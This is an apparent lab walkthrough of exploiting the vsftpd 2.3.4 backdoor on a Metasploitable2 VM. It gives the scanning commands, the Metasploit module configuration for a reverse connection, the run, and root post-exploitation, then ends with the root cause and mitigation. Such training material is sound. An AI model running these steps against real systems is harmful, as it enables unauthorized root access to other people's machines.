# Exploiting vsftpd 2.3.4 Backdoor on Metasploitable2

A walkthrough of discovering and exploiting the well-known vsftpd 2.3.4 backdoor vulnerability on a Metasploitable2 virtual machine, using Kali Linux as the attacking machine.

> ⚠️ **Disclaimer:** This exercise was performed entirely within an isolated lab environment using [Metasploitable2](https://sourceforge.net/projects/metasploitable/), an intentionally vulnerable VM designed for security training. Never run these steps against systems you do not own or have explicit written permission to test.

## Lab Setup

| Machine | IP Address |
|---|---|
| Kali Linux (attacker) | 192.168.56.102 |
| Metasploitable2 (target) | 192.168.56.101 |

Both machines are on the same host-only virtual network (`192.168.56.0/24`).

## 1. Host Discovery

Identify live hosts on the local subnet with `arp-scan`:

```bash
sudo arp-scan -l
```

<img width="543" height="146" alt="photo_2026-12-01_12-48-12(1)" src="https://github.com/user-attachments/assets/d928a1d1-452a-4056-a01d-bec15f2c7277" />


The target machine is identified at **192.168.56.101**.

## 2. Service Enumeration

Run an `nmap` version scan against the target to enumerate open ports and running services:

```bash
nmap -sV 192.168.56.101
```

<img width="687" height="396" alt="photo_2026-12-01_12-48-09(2)" src="https://github.com/user-attachments/assets/7a6af7bd-9d21-4671-8ee2-7d17ef8c4087" />


The standout finding is **vsftpd 2.3.4** on port 21 — this version has a well-documented backdoor vulnerability.

Confirm the attacker's own network interface with `ifconfig`:

```bash
ifconfig
```

<img width="434" height="311" alt="photo_2026-12-01_12-48-05(3)" src="https://github.com/user-attachments/assets/4e2be33f-6dbf-4515-a4a9-510dad04eb8d" />


## 3. Exploitation with Metasploit

Launch the Metasploit console:

```bash
msfconsole
```
<img width="679" height="331" alt="metasploit(1)" src="https://github.com/user-attachments/assets/047ab993-d472-47bf-9295-e5b8f93e906f" />

Search for a module matching the vulnerable service:

```
msf > search vsftpd
```

<img width="690" height="135" alt="metasploit(2)" src="https://github.com/user-attachments/assets/939c5a26-8e0c-4a22-89f3-c2f889483791" />


Select the module:

```
msf > use 0
msf exploit(unix/ftp/vsftpd_234_backdoor) > show options
```
<img width="1280" height="455" alt="metasploit(3)" src="https://github.com/user-attachments/assets/a6da29de-000e-4820-a34e-a617fd9c60c8" />

### Configure the Module

Set the target host and the local host (attacker IP, used for the reverse connection):

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.101
msf exploit(unix/ftp/vsftpd_234_backdoor) > set LHOST 192.168.56.102
```

Verify the final configuration:

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > show options
```

<img width="1280" height="477" alt="metasploit(4)" src="https://github.com/user-attachments/assets/a6f203d3-0dd3-4164-94a4-f96ae8a3bddc" />


### Run the Exploit

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > run
```

<img width="583" height="97" alt="metasploit(5)" src="https://github.com/user-attachments/assets/62009ee0-5ca0-4c9c-9c17-365cd4e7ab32" />


A Meterpreter session opens successfully.

## 4. Post-Exploitation

Confirm the privilege level obtained:

```
meterpreter > getuid
Server username: root
```
<img width="130" height="23" alt="metasploit(6)" src="https://github.com/user-attachments/assets/ec592332-574c-4b2c-abe8-7d1aaad2ce00" />

The backdoor grants an immediate **root** shell — no privilege escalation required.

List the root filesystem:

```
meterpreter > ls
Listing: /
```

<img width="613" height="341" alt="metasploit(7)" src="https://github.com/user-attachments/assets/5180c996-5ac3-404e-85f7-c906645781e0" />


## Summary

| Step | Tool | Purpose |
|---|---|---|
| 1 | `arp-scan` | Discover live hosts on the network |
| 2 | `nmap -sV` | Enumerate services and identify vsftpd 2.3.4 |
| 3 | `msfconsole` | Search and configure the matching exploit module |
| 4 | `vsftpd_234_backdoor` | Exploit the backdoor to gain a root Meterpreter session |

**Root cause:** vsftpd 2.3.4 source archives distributed between June 30 and July 1, 2011 were maliciously modified to include a backdoor. Receiving a `:)` smiley in the username during FTP login triggers a listener on port 6200, granting a root shell. Metasploit's module automates the trigger and payload delivery.

**Mitigation:** Always verify checksums/signatures of downloaded software, keep services patched and updated, and never run outdated, unmaintained FTP daemons on production systems.

## References

- [Metasploitable2 Documentation](https://sourceforge.net/projects/metasploitable/)
- [Rapid7 - VSFTPD v2.3.4 Backdoor Command Execution](https://www.rapid7.com/db/modules/exploit/unix/ftp/vsftpd_234_backdoor/)
